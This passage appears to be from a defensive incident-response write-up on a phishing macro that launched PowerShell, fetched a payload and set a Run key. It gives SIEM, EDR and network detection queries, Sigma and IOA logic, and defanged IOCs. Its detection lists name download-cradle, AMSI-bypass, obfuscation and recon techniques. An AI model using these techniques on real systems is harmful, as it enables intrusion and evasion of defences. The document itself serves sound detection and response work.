- **Download alternatives:** `Invoke-WebRequest` (`iwr`), `Invoke-RestMethod` (`irm`), `System.Net.Http.HttpClient`, `DownloadData()`, `Net.Sockets.TcpClient`, or layered `GzipStream`/`DeflateStream`/XOR decoding on top of Base64.
- **Obfuscation tricks:** string concatenation (`'Down'+'loadString'`), backticks (``N`ew-Object``), `[char]` arrays, and `-f` format strings.
- **Additional `4104`/`4103` red flags:** AMSI/ETW/logging-tamper terms (`AmsiUtils`, `amsiInitFailed`, `EtwEventWrite`, `ScriptBlockLogging`) and recon commands (`whoami /all`, `ipconfig /all`, `nltest /dclist`, `Get-ADUser`).

#### C. PowerShell Event ID `4103` — Module Logging (Pipeline Execution)
```spl
index=windows source="WinEventLog:Microsoft-Windows-PowerShell/Operational" EventCode=4103
Computer="FIN-LAP-0241"
| table _time Computer UserID ProcessID HostApplication ContextInfo Payload
| sort 0 _time
```
*(Useful for capturing pipeline parameters and `WebClient` cmdlet/method invocations when full script blocks are obfuscated or fragmented.)*

#### D. PowerShell Engine Lifecycle — Event IDs `400`, `403` & `800`
```spl
index=windows (EventCode=400 OR EventCode=403 OR EventCode=800) Computer="FIN-LAP-0241"
| table _time Computer EventCode HostApplication HostVersion EngineVersion RunspaceId UserID ProcessID Details
| sort 0 _time
```
*(Confirms execution window start/stop times and checks for **PowerShell v2 downgrade attacks** — `EngineVersion=2.0` bypasses 4104 Script Block Logging and AMSI!)*

#### E. Windows Defender / AMSI & Tamper Detection (`1116`, `1117`, `1118`, `5001`, `5007`)
```spl
index=windows source="WinEventLog:Microsoft-Windows-Windows Defender/Operational"
EventCode IN (1116, 1117, 1118, 1119, 5001, 5007, 5010, 5012) Computer="FIN-LAP-0241"
| table _time Computer EventCode ThreatName SeverityName ActionName CategoryName Path ProcessName
| sort 0 _time
```
*(Verifies whether AMSI/Defender flagged or missed the script, and rules out defense evasion such as disabling Real-Time Protection or adding exclusions.)*

#### F. Scheduled Tasks, New Services & Security Log Tampering (`4698`, `4699`, `4702`, `7045`, `1102`)
```spl
index=windows Computer="FIN-LAP-0241"
(EventCode IN (4698, 4699, 4700, 4702, 7045, 1102, 104))
| table _time Computer EventCode SubjectUserName TaskName ServiceName ImagePath ServiceType StartType
| sort 0 _time
```
*(Checks alternative persistence mechanisms — Scheduled Tasks, Services — and confirms Windows Event Logs were not cleared.)*

---

### 5.4 Tool 4 — Splunk: Sysmon Deep Dive (Complete Post-Exploitation Telemetry)

| Sysmon EID | Event Name | Use / What It Detects | Role / Finding in `INC-2026-0142` |
| :--- | :--- | :--- | :--- |
| **`1`** | Process Creation | Process tree with decimal PID, unique `ProcessGuid`, hashes & `ParentCommandLine` | **HIT:** `WINWORD.EXE` → `powershell.exe` (PID `4820`) |
| **`3`** | Network Connection | Exact outbound/inbound IP:port mapped to originating process | **HIT:** `powershell.exe` → `198.51.100[.]25:443` (`09:06:15`) |
| **`7`** | Image / DLL Loaded | Unsigned / temp-path DLL loads & `.NET` side-loading | Checked unexpected modules loaded by `powershell.exe` |
| **`8`** | CreateRemoteThread | Cross-process memory injection into another process | Negative check (**none observed**; cross-checked Falcon) |
| **`10`** | Process Access | Memory reads targeting **`lsass.exe`** (credential dumping) | **Negative:** no suspicious LSASS access observed |
| **`11`** | File Create | Tracks dropped binaries or lure staging paths (`Downloads\` vs `Content.Outlook\`) | Verify whether `Updater.exe` or `.docm` hit disk |
| **`12 / 13 / 14`** | Registry Create / Set / Rename | ASEP persistence keys (`Run`, `RunOnce`, `Winlogon`) | **HIT (EID `13`):** `HKCU\...\Run\Updater` → `Updater.exe` (`09:07:02`) |
| **`15`** | FileCreateStreamHash | **Mark-of-the-Web (`Zone.Identifier`)** source URL/referrer | **Proves** whether `.docm` came from `/verify` URL vs. Outlook |
| **`17 / 18`** | Named Pipe Create / Connect | C2 framework IPC indicators (e.g., Cobalt Strike pipes) | Negative check (**none observed**) |
| **`19 / 20 / 21`** | WMI Filter / Consumer / Binding | Fileless WMI event subscription persistence | **Negative:** no WMI persistence observed |
| **`22`** | DNS Query | Ties domain lookup directly to originating `Image` + `ProcessId` | **HIT:** `powershell.exe` → `invoice-review-example[.]com` (`09:06:12`) |
| **`23 / 26`** | File Delete (Archived / Detected) | Anti-forensics deletion of dropper/lure artifacts | Check whether `Updater.exe` or `.docm` existed transiently |

#### Key Sysmon SPL Queries
```spl
# 1. Process Creation + File Creation + MotW (Zone.Identifier) + File Deletion
index=sysmon EventCode IN (1, 11, 15, 23, 26) Computer="FIN-LAP-0241"
| table _time EventCode Computer User Image ProcessId ProcessGuid ParentImage CommandLine TargetFilename Contents Hash
| sort 0 _time

# 2. DNS (22) & Outbound Network (3) tied to PowerShell PID/GUID
index=sysmon EventCode IN (3, 22) Computer="FIN-LAP-0241"
(Image="*powershell*" OR QueryName="*invoice-review-example*" OR DestinationIp="198.51.100.25")
| table _time EventCode Computer Image ProcessId ProcessGuid QueryName QueryResults DestinationIp DestinationPort Protocol Initiated
| sort 0 _time

# 3. Registry Run-Key Persistence (12, 13, 14)
index=sysmon EventCode IN (12, 13, 14) Computer="FIN-LAP-0241"
| search TargetObject IN ("*CurrentVersion\\Run*", "*CurrentVersion\\RunOnce*", "*Winlogon*", "*Explorer\\Shell Folders*")
| table _time EventCode Computer User Image ProcessGuid TargetObject Details
| sort 0 _time

# 4. Defense Check — LSASS Access (10), Remote Thread Injection (8), Named Pipes (17/18)
index=sysmon Computer="FIN-LAP-0241"
((EventCode=10 TargetImage="*\\lsass.exe") OR EventCode IN (8, 17, 18))
| table _time EventCode Computer SourceImage TargetImage PipeName GrantedAccess CallTrace
| sort 0 _time

# 5. Persistence Negative Check — WMI Event Subscriptions (19, 20, 21)
index=sysmon EventCode IN (19, 20, 21) Computer="FIN-LAP-0241"
| table _time EventCode Computer EventNamespace Name Query Consumer Destination
| sort 0 _time
```

> [!NOTE]
> **Reporting Negative Findings Honestly:** If Sysmon EID `10` (LSASS) and `19–21` (WMI) return zero hits, **do not exaggerate the incident** by implying credential dumping or WMI persistence happened. State clearly: *"No evidence of LSASS access or WMI persistence in the available telemetry; further validated against Falcon `ProcessInjected`/credential-theft detections and AD/Entra auth logs."*

---

### 5.5 Tool 5 — Network Telemetry: Proxy (SWG), Firewall (NGFW), DNS & Zeek/NDR

#### A. Secure Web Gateway / Proxy Logs (e.g., Zscaler / Blue Coat)
```spl
index=proxy (src_ip="10.20.14.25" OR user="j.smith")
(url="*invoice-review-example.com*" OR dest_ip="198.51.100.25")
| table _time src_ip user url http_method http_status user_agent action
    bytes_out bytes_in dest_ip category ssl_decrypted
| sort 0 _time
```
**Illustrative Finding:** `09:06:15` — `GET hxxps://invoice-review-example[.]com/payload`, HTTP `200`, `Allowed`, `850 B` out / `18,600 B` in, Category: *Newly Observed / Uncategorized*. *(Check `user_agent` — default `.NET`/PowerShell user agents stand out immediately — and check whether `ssl_decrypted` / TLS inspection was enabled!)*

**Check for C2 Beaconing (periodic intervals / jitter after initial download):**
```spl
index=proxy src_ip="10.20.14.25" dest_ip="198.51.100.25"
| sort 0 _time
| streamstats current=f last(_time) as prev_time by src_ip dest_ip
| eval interval_sec = _time - prev_time
| stats count avg(interval_sec) as avg_int stdev(interval_sec) as std_int sum(bytes_out) as total_out sum(bytes_in) as total_in by src_ip dest_ip url
```

#### B. Next-Gen Firewall (Palo Alto / Fortinet)
```spl
index=firewall src_ip="10.20.14.25" dest_ip="198.51.100.25"
| table _time src_ip dest_ip dest_port protocol app action rule_name session_id bytes_sent bytes_received
| sort 0 _time
```
**Illustrative Finding:** `ALLOW` via rule `Internet-Outbound-HTTPS` (`TCP/443`, `850 B` sent / `18,600 B` received). Also verify whether **East-West firewall rules** saw outbound SMB (`445`), WinRM (`5985`/`5986`), RDP (`3389`), or Kerberos/LDAP sweeps from `10.20.14.25`.

#### C. Core DNS Logs (Infoblox / BIND / Windows DNS)
```spl
index=dns src_ip="10.20.14.25" query="*invoice-review-example.com*"
| table _time src_ip query query_type response_code answers ttl resolver_ip
| sort 0 _time
```
**Enterprise check for similar newly registered domains / DGA from the host:**
```spl
index=dns src_ip="10.20.14.25"
| stats count dc(query) as unique_queries values(response_code) as rcodes by src_ip query_type
```

#### D. NDR / Zeek Logs & `tshark` PCAP Checks
If network sensor (Zeek / Corelight / ExtraHop) or packet capture is available:
```spl
# Zeek SSL / JA3 fingerprint & connection check (even without full TLS decryption!)
index=zeek (sourcetype="zeek:conn" OR sourcetype="zeek:ssl" OR sourcetype="zeek:dns")
("10.20.14.25" AND ("198.51.100.25" OR "invoice-review-example.com"))
| table _time sourcetype id.orig_h id.resp_h id.resp_p query server_name ja3 ja3s subject issuer orig_bytes resp_bytes conn_state
| sort 0 _time
```
```bash
# Quick tshark inspection on captured PCAP for C2 / DNS / TLS SNI / JA3
tshark -r incident_capture.pcap -Y "ip.addr==198.51.100.25 || dns.qry.name contains \"invoice-review-example\"" \
  -T fields -e frame.time -e ip.src -e ip.dst -e tcp.dstport -e dns.qry.name -e tls.handshake.extensions_server_name
```

---

### 5.6 Tool 6 — Identity & Authentication Telemetry (AD, Entra ID & VPN)

Because an attacker with code execution may steal browser session cookies, Kerberos tickets, or cloud tokens even **without** dumping LSASS:

#### A. Active Directory Logon & Lateral Authentication (Splunk)
```spl
index=windows EventCode IN (4624, 4625, 4634, 4648, 4768, 4769, 4776)
(TargetUserName="j.smith" OR SubjectUserName="j.smith" OR IpAddress="10.20.14.25" OR WorkstationName="FIN-LAP-0241")
| table _time Computer EventCode LogonType TargetUserName SubjectUserName IpAddress WorkstationName ServiceName TicketEncryptionType Status FailureReason
| sort 0 _time
```
*What to check:* unexpected Type `3` (network) or Type `10` (RDP) logons to other servers, `4648` explicit credentials, Kerberos RC4 (`0x17`) `4769` spikes (Kerberoasting), or sudden post-`09:06` authentication from an anomalous source IP.

#### B. Microsoft Entra ID / Cloud SSO (`SigninLogs` & `AuditLogs`)
```kql
let TargetUser = "j.smith@company.example";
let IncidentTime = datetime(2026-12-19T09:00:00Z);
SigninLogs
| where TimeGenerated >= IncidentTime - 2h
| where UserPrincipalName =~ TargetUser
| project TimeGenerated, AppDisplayName, IPAddress, Location, DeviceDetail, UserAgent, ResultType, ConditionalAccessStatus, RiskLevelDuringSignIn
| order by TimeGenerated asc
```
*(Also check `AADNonInteractiveUserSignInLogs` for **token replay** from unfamiliar ASNs/IPs, and `AuditLogs` for MFA method additions, password resets, or illicit OAuth app consents.)*

#### C. VPN / DHCP / Asset Context
Confirm `10.20.14.25` was exclusively assigned to `FIN-LAP-0241` / `j.smith` during `09:00–09:30` (avoid NAT/DHCP lease attribution errors during incident response!).

---

### 5.7 Tool 7 — Cross-Platform Bonus: Microsoft Defender for Endpoint (MDE KQL)

If asked how you would perform the identical endpoint investigation in an MDE/Sentinel shop:
```kql
let Host = "FIN-LAP-0241";
let Start = datetime(2026-12-19T08:55:00Z);
union DeviceProcessEvents, DeviceNetworkEvents, DeviceRegistryEvents, DeviceFileEvents
| where Timestamp >= Start and DeviceName has Host
| where InitiatingProcessFileName =~ "winword.exe"
     or FileName =~ "powershell.exe"
     or RemoteIP == "198.51.100.25"
     or RemoteUrl has "invoice-review-example.com"
     or RegistryKey has @"CurrentVersion\Run"
| project Timestamp, ActionType, InitiatingProcessFileName, FileName, ProcessCommandLine, RemoteIP, RemoteUrl, RegistryKey, RegistryValueData, FolderPath, SHA256
| order by Timestamp asc
```

---

### 5.8 Tool 8 — Threat Intelligence, Sandbox & Deep DFIR Forensics

| Tool / Source | Purpose | Safe Handling / Key Artifact |
| :--- | :--- | :--- |
| **VirusTotal / Falcon Intel / MISP / URLScan** | Enrich domain, IP, URL, `.docm` SHA256, `Updater.exe` SHA256 | Check **domain age**, ASN, passive DNS, TLS cert issuer/SAN, related malware family & campaign infrastructure |
| **Joe Sandbox / Falcon Sandbox / ANY.RUN** | Dynamic detonation of `Invoice_December.docm` & decoded payload | Extract VBA macros (`olevba`), deobfuscated PowerShell, dropped payloads, C2 URIs, mutexes *(**never** browse live phishing links on a corp host)* |
| **Velociraptor / KAPE** | Fast forensic triage collection before wipe/reimage | Collect Prefetch, Amcache, Shimcache, SRUM (network bytes per exe), `$MFT`, EVTX, Browser History, `ConsoleHost_history.txt`, Registry `NTUSER.DAT` |
| **Volatility 3 (Memory Image)** | Recover **fileless** stage-2 payload injected in memory | `windows.pslist`, `windows.cmdline`, `windows.netscan`, `windows.malfind` (RWX regions), `windows.memmap --pid 4820 --dump` |

---

## 6. Why Initial Controls Did Not Prevent the Compromise

| Control Layer | What Happened | Root Cause (No Blame — Engineering View) | Remediation |
| :--- | :--- | :--- | :--- |
| **Proofpoint ATP** | Delivered `MSG-8F32A91`, later flipped to *Malicious* | Zero-hour / newly staged phishing domain had insufficient reputation at `09:00:12`; delayed sandbox verdict | Shorten dynamic hold / aggressive newly registered domain rules + enable automated TRAP/CLEAR auto-purge |
| **Legacy AV / Signatures** | No block on initial execution | Fileless PowerShell loader avoided writing a known-bad PE file to disk | Rely on behavioral EDR + AMSI + script block telemetry, not hash signatures alone |
| **CrowdStrike Falcon** | Generated High alert (`ldt-2026-00142`), did not terminate early | Prevention policy may have been tuned to *Detect* or relied on threshold scoring for Office→PS macros | Promote high-confidence IOA (*Office spawning encoded PS + network*) to **Block / Kill** after pilot tuning |
| **Proxy / SWG** | Permitted `GET /payload` (`200 OK`) | Domain was *Newly Observed / Uncategorized* and allowed by policy; verify TLS decryption coverage | Block or warn/isolate **Newly Registered / Uncategorized** domains for Finance/high-risk users; verify TLS inspection |
| **NGFW** | Allowed TCP/443 outbound | Traffic matched standard `Internet-Outbound-HTTPS` rule; destination IP not yet in TI blocklist | Feed real-time TI (Falcon/MISP) to NGFW EDLs; restrict direct outbound egress bypassing proxy |
| **Office / Windows Policy** | Macro ran under `j.smith` | Macros-from-internet not fully blocked via GPO / Attack Surface Reduction (ASR) rules | Enable **Block macros from internet**, **ASR rule** (*Block Office from creating child processes*), and **Constrained Language Mode** |

---

## 7. Enterprise-Wide Threat Hunting & Lateral Movement Scoping

Before declaring the incident contained, I hunted across the **entire enterprise** (minimum 14–30 days lookback):

```spl
# 1. Fast CIM/tstats hunt for Office spawning script interpreters / LOLBins enterprise-wide
| tstats `security_content_summariesonly` count min(_time) as firstTime max(_time) as lastTime
  values(Processes.process) as cmd values(Processes.user) as users
  from datamodel=Endpoint.Processes
  where Processes.parent_process_name IN ("WINWORD.EXE","EXCEL.EXE","POWERPNT.EXE","OUTLOOK.EXE")
    AND Processes.process_name IN ("powershell.exe","pwsh.exe","cmd.exe","mshta.exe","wscript.exe","cscript.exe","rundll32.exe","certutil.exe")
  by Processes.dest Processes.parent_process_name Processes.process_name

# 2. IOC sweep across Proxy / DNS / Firewall for the domain & IP
| tstats count min(_time) as firstTime max(_time) as lastTime values(Web.user) as users values(Web.url) as urls
  from datamodel=Web where (Web.dest="198.51.100.25" OR Web.url="*invoice-review-example.com*")
  by Web.src Web.dest Web.action

# 3. Lateral movement check originating from FIN-LAP-0241 (10.20.14.25)
index=firewall src_ip="10.20.14.25" dest_port IN (22, 135, 139, 445, 3389, 5985, 5986)
| stats count values(dest_port) as ports by src_ip dest_ip action
| sort - count

# 4. Persistence sweep across fleet for matching Run-key value name/path
index=sysmon EventCode=13 TargetObject="*CurrentVersion\\Run*"
(Details="*Updater.exe*" OR TargetObject="*\\Updater")
| table _time Computer User Image TargetObject Details
```

---

## 8. Incident Response & Remediation (NIST SP 800-61r2 / PICERL)

1. **Preparation:** Verified Falcon sensor health, Splunk PowerShell 4104/4103 & Sysmon coverage, Proofpoint TAP ingestion, and IR runbook comms channel (legal/privacy/Finance leadership).
2. **Detection & Analysis:** Triaged `ldt-2026-00142`, correlated Proofpoint + Falcon + Splunk + Network + Identity, captured volatile evidence via RTR/Velociraptor **before** killing processes or rebooting *(preserving in-memory stage-2 payload)*.
3. **Containment (09:20+):**
   - **Host:** Network-contained `FIN-LAP-0241` via CrowdStrike Falcon (stops C2 while retaining RTR access).
   - **Email:** Purged `MSG-8F32A91` and related campaign messages across all mailboxes via Proofpoint TRAP/CLEAR; blocked sender domain.
   - **Identity:** Reset `j.smith`'s AD/Entra password, revoked active refresh tokens / Kerberos sessions, forced MFA re-enrollment review.
   - **Network:** Blocked `invoice-review-example[.]com`, `198.51.100[.]25`, and `Invoice_December.docm` / payload SHA256s across Proxy, DNS sinkhole, NGFW, and EDR IOC blocklist.
4. **Eradication:**
   - Removed unauthorized `HKCU\...\Run\Updater` entry & verified no scheduled tasks, services, WMI subscriptions, startup entries, or dropped binaries remained.
   - Because in-memory code execution occurred and persistence was attempted, **recommended full bare-metal / golden-image reimage** of `FIN-LAP-0241` (after forensic image/artifact preservation) rather than trusting AV cleanup alone.
5. **Recovery:**
   - Provisioned clean replacement laptop for `j.smith` with verified EDR/Sysmon/ASR baseline to minimize Finance business disruption.
   - Enhanced monitoring on `j.smith`'s account and Finance peers for 14 days (watching for BEC, wire-fraud reply-chain hijacking, or repeat lures).
6. **Post-Incident / Lessons Learned:**
   - Documented formal PIR (Post-Incident Review) with root cause, MTTD (~6.5 min), MTTR/MTTC (~14 min), control gaps, owners, and SLA due dates.
   - Conducted targeted phishing-awareness coaching with Finance (*non-punitive* — blame discourages early reporting!).

---

## 9. Detection Engineering Rules Added

### Sigma Detection Rules Mapped to This Incident
- [`detections/sigma/win_ps_scriptblock_download_and_decode.yml`](../detections/sigma/win_ps_scriptblock_download_and_decode.yml) — PowerShell Script Block (`4104`) combining remote download cradle + Base64 decode / dynamic execution (`T1059.001`, `T1027`, `T1105`).
- Complementary companion rules to pair in production (not yet published in this branch): Office applications spawning PowerShell/LOLBins (`T1204.002`, `T1059.001`) and encoded/Base64 PowerShell command-line flags (`T1059.001`, `T1027`).

### Custom Splunk Correlation Alert (SPL)
```spl
index=windows (EventCode=4688 OR EventCode=1)
  match(CreatorProcessName, "(?i)\\(winword|excel|powerpnt|outlook)\.exe$")
  match(NewProcessName, "(?i)\\(powershell|pwsh)\.exe$")
| join type=inner max=0 Computer [
    search index=windows EventCode=4104
    | where match(ScriptBlockText, "(?i)(WebClient|DownloadString|DownloadData|Invoke-RestMethod|Invoke-WebRequest)")
        AND match(ScriptBlockText, "(?i)(FromBase64String|Invoke-Expression|\bIEX\b|Reflection\.Assembly)")
    | rename ProcessID as ps_pid
    | fields Computer ps_pid ScriptBlockId ScriptBlockText
]
| table _time Computer SubjectUserName CreatorProcessName NewProcessName Process_Command_Line ScriptBlockId ScriptBlockText
```
*(In production, prefer `tstats` + lookup enrichment over `join` for scale and memory limits; also tune out IT-approved macro/add-in paths by signer/hash + command-line allowlist, not broad parent-process exclusions.)*

### Custom CrowdStrike Falcon IOA Concept
- **Rule Name:** `Custom_Office_Spawns_Networked_Obfuscated_PS`
- **Action:** `Kill Process` / `Detect` (pilot in `Detect` for 7 days across Finance, then promote to `Kill`)
- **Logic:** Grandparent/Parent matches `(winword|excel|powerpnt|outlook)\.exe` AND Image matches `(powershell|pwsh)\.exe` AND CommandLine matches `(-enc|-EncodedCommand|-w\s+hidden|FromBase64String|DownloadString)` OR followed within 60s by external `NetworkConnectIP4` / `AsepValueUpdate`.

### Hardening Checklist
- Block macros from the internet via GPO / Microsoft 365 Apps security baseline.
- Deploy **Microsoft Defender ASR Rules** (*Block Office applications from creating child processes*, *Block Win32 API calls from Office macros*, *Block obfuscated scripts*).
- Enforce **PowerShell Constrained Language Mode (CLM)** via AppLocker / WDAC for standard users and **disable PowerShell v2**.
- Enable **AMSI + Script Block Logging (`4104`) + Module Logging (`4103`) + Process Creation Command-Line Auditing (`4688`)** across all endpoints.
- Restrict **Newly Registered / Uncategorized Domains** at Proxy/SWG and verify TLS inspection exceptions for high-risk departments (Finance, HR, Execs).

---

## 10. Defanged IOC Table

| Type | Indicator | Context / Role |
| :--- | :--- | :--- |
| **Email Message ID** | `MSG-8F32A91` | Initial phishing delivery |
| **Sender Address** | `billing@vendor-example[.]com` | Spoofed/malicious sender (RFC 2606 example) |
| **Attachment** | `Invoice_December.docm` | Macro-enabled lure document |
| **URL (Email)** | `hxxps://invoice-review-example[.]com/verify` | Clicked lure URL (`09:05:41`) |
| **URL (Payload)** | `hxxps://invoice-review-example[.]com/payload` | Stage-2 payload retrieval (`09:06:15`, HTTP `200`) |
| **Domain** | `invoice-review-example[.]com` | C2 / payload hosting domain |
| **IPv4** | `198.51.100[.]25` | Destination IP over TCP/443 (RFC 5737 example) |
| **Registry Key** | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater` | Attempted user-level persistence |
| **File Path** | `C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Updater.exe` | Referenced persistence binary |

---

## 11. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Observed Evidence |
| :--- | :--- | :--- | :--- |
| **Initial Access** | `T1566.001` / `T1566.002` | Spearphishing Attachment / Link | `Invoice_December.docm` & `hxxps://invoice-review-example[.]com/verify` |
| **Execution** | `T1204.002` | User Execution: Malicious File / Link | User clicked URL (`09:05:41`) & opened Word document |
| **Execution** | `T1059.001` | PowerShell | `WINWORD.EXE` spawned `powershell.exe` (`4104`/`4103`/`4688`) |
| **Defense Evasion** | `T1027` | Obfuscated Files or Information | Encoded command line & Base64-decoded stage-2 content |
| **Persistence** | `T1547.001` | Registry Run Keys / Startup Folder | `HKCU\...\Run\Updater` → `Updater.exe` |
| **Command & Control** | `T1071.001` | Application Layer Protocol: Web Protocols | Outbound HTTPS `GET /payload` (`TCP/443`, `18.6 KB`) |
| **Command & Control** | `T1105` | Ingress Tool Transfer | `WebClient.DownloadString` retrieving remote payload |

---

## 12. Related Companion Guide
- For **60-second & 3-minute interview pitches**, **STAR framing**, **18 tough SOC L3/L4 Q&As**, and **interviewer traps to avoid**, see [`inc-2026-0142-interview-prep.md`](inc-2026-0142-interview-prep.md).
